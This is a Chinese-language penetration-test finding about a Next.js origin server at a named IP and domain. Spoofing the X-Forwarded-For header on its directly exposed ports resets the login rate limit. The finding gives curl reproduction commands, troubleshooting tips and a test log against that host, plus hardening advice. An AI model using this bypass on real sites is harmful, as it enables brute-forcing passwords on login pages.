# Next.js 源站端口 3011/3012/3013 公网直连 + 原样采信 X-Forwarded-For：伪造 XFF 逐请求重置登录限流（429→405）

## 一句话
对外 443 由 Caddy 反代（登录限流按真实来源 IP 计、伪造 XFF 无效）；但同一后端的 Next.js 源站在公网另听 3011/3012/3013（同数据、同鉴权面）。直连这三个端口时，应用把客户端可控的 `X-Forwarded-For` 原样当作客户端 IP —— 同一请求加伪造 XFF 即把 `429 {"code":10005,"message":"登录请求过于频繁，请稍后再试"}` 立即重置为 `405 {"code":10001,"message":"Request method not supported"}`（限流门放行、落到方法校验），逐请求换值可无限重置。构成 IP 级限流/封禁绕过原语，直接削弱后台与管理面口令防护；同时 Node 运行时直连绕开反代层的 TLS 策略、请求体限制、Header 清洗等加固。

## 前置条件
- 零凭据 / 零 Cookie / 零账号。
- 已知源站 IP + 直连可达的 Next.js 监听端口（本例 `152.53.227.148:3011 / 3012 / 3013`，三端口同构）。
- **必须 `curl --noproxy '*'` 直连**：经代理会改出口 IP、可能改写请求头 → 假阴性。
- 429 是应用层 JSON 信封（`content-type: application/json;charset=UTF-8`）；若 429 是 CDN/WAF 的 HTML 页，本条不适用。

## 判据（四步缺一不可）
1. 端口是 Next.js 本体：`X-Powered-By: Next.js`、**无** `Server: Caddy`、页面 canonical 指向 `http://localhost:3000`。
2. 与 443 同后端同数据：同路径响应 md5/字节一致（本例 `/api/site/config` 两侧 md5 均 `685dc653b349d5a0d9872aed71cf0c0f`；`/api/products` 两侧 200/11222B）。
3. 核心分叉（成对、同刻）：同请求
   - 不带 XFF → `429` `{"code":10005,...}`；
   - 带 `X-Forwarded-For: <任意新值>` → `405` `{"code":10001,...}`；换值可重复；去掉 XFF 又回 429（可逆）。
   > 405 是「限流已放行」的正常方法校验响应，不是业务数据；判据是 429→405 的可逆分叉，不能只看单发 405。
4. 对照：443 侧同路径不受伪造 XFF 影响（GET 加不加 XFF 均 405；POST 假凭据按真实 IP 被 429）；且 `X-Real-IP` 不生效、唯一被采信的头是 `X-Forwarded-For` → 分叉证明 3011/3012/3013 是唯一绕过点。

## 复现命令
```bash
O=152.53.227.148      # <ORIGIN_IP>
D=chong.nerver.cc     # <DOMAIN>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 指纹：确认是 Next.js 源站本体（而非另一个反代）
curl -sS -i --noproxy '*' -A "$UA" "http://$O:3011/" | head -20
#   期望：X-Powered-By: Next.js；无 Server: Caddy

# 1) 同后端：同路径与 443 侧比 md5
curl -sS --noproxy '*' "http://$O:3011/api/site/config" -o a
curl -sS "https://$D/api/site/config" -o b
md5sum a b      # 两侧应完全相同

# 2) 429 基线（该出口已在限流状态；若未满先少量 POST 把桶打满，10~20 发即可）
curl -sS -i --noproxy '*' -A "$UA" "http://$O:3011/api/auth/login"
#   HTTP/1.1 429 Too Many Requests
#   {"code":10005,"message":"登录请求过于频繁，请稍后再试"}     (69B)

# 3) 关键一发：加伪造 XFF → 429 立即消失
curl -sS -i --noproxy '*' -A "$UA" -H 'X-Forwarded-For: 1.2.3.4' "http://$O:3011/api/auth/login"
#   HTTP/1.1 405 Method Not Allowed
#   {"code":10001,"message":"Request method not supported"}     (55B)

# 4) 可重复 + 反证（都做）
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' -H 'X-Forwarded-For: 5.6.7.8' "http://$O:3011/api/auth/login"  # 405
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*'                                "http://$O:3011/api/auth/login"  # 仍 429
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' -H 'X-Real-IP: 9.9.9.9'        "http://$O:3011/api/auth/login"  # 429（不生效）

# 5) 对照 443（Caddy 后）：伪造 XFF 无效
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' -H 'X-Forwarded-For: 1.2.3.4' "https://$D/api/auth/login"  # 405
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' -X POST -H 'Content-Type: application/json' \
  --data '{"username":"zz_probe","password":"x"}' "https://$D/api/auth/login"                                      # 429（按真实 IP）
# 3012 / 3013 重复步骤 2~4，应同构。
```

## 危害
- 登录 / 验证码 / OTP / 下单等**一切以客户端 IP 为键的限流、封禁、配额**在这些端口上被完全穿透：逐请求换 XFF 即可无限重置 —— 后台/管理面口令验证防护等同被解除。
- Node 运行时直连：绕过反代层的 TLS 策略、请求体大小限制、路径归一化、Header 清洗等加固。
- 边界如实记录：本条是「IP 判定可伪造 + 源站端口暴露」原语，单独不构成账号接管/访问控制绕过，需与口令验证、用户名枚举等组合使用。

## 常见失败原因
- **走代理**：出口 IP 变化或 XFF 被再次改写 → 假阴性。必须 `--noproxy '*'`（或 requests `trust_env=False`）。
- **未先造 429 基线**：干净 IP 上 GET 本来就可能回 405，会把「正常」误判为「绕过」。必须成对：同刻 无XFF=429 / 有XFF=405，且去掉 XFF 又回 429。
- 复用的伪造 XFF 值其桶也满了 → 换一个从未用过的值。
- 429 来自 CDN/WAF（HTML、带 Server 头）→ 加 XFF 无效，属另一类问题。
- 端口连不上或全 404 → 端口已关或加了来源白名单，本条不成立。

## 加固建议
- Node/Next.js 只监听 127.0.0.1 或反代内网 IP；防火墙仅放行反代来源。
- 反代（Caddy/nginx）收紧 trusted_proxies，并在入口重写/剥离客户端 XFF。
- 应用仅在「来源是可信代理」时才读 XFF；限速键回退到 socket 地址。

## 实测记录（task#204 / finding_id=1922，2026-11-11 10:50–10:54 UTC，全部 --noproxy '*' 直连）
- `GET http://152.53.227.148:3011/` → 200 + `X-Powered-By: Next.js`、无 `Server: Caddy`、canonical `http://localhost:3000`；
- 同数据：`/api/site/config` 两侧 md5 均 `685dc653b349d5a0d9872aed71cf0c0f`；`/api/products` 两侧 200/11222B；
- 成对证据：无 XFF → `429 {"code":10005,"message":"登录请求过于频繁，请稍后再试"}`(69B)；加 `X-Forwarded-For: 1.2.3.4` → `405 {"code":10001,"message":"Request method not supported"}`(55B)；
- 换 `5.6.7.8` 同样 405（可重复）；不加 XFF 仍 429；`X-Real-IP: 9.9.9.9` 无效；
- 对照 443：同路径 GET 加 XFF 仍 405、POST 假凭据被 429（按真实 IP）→ 3011/3012/3013 为唯一绕过点；3012/3013 同构。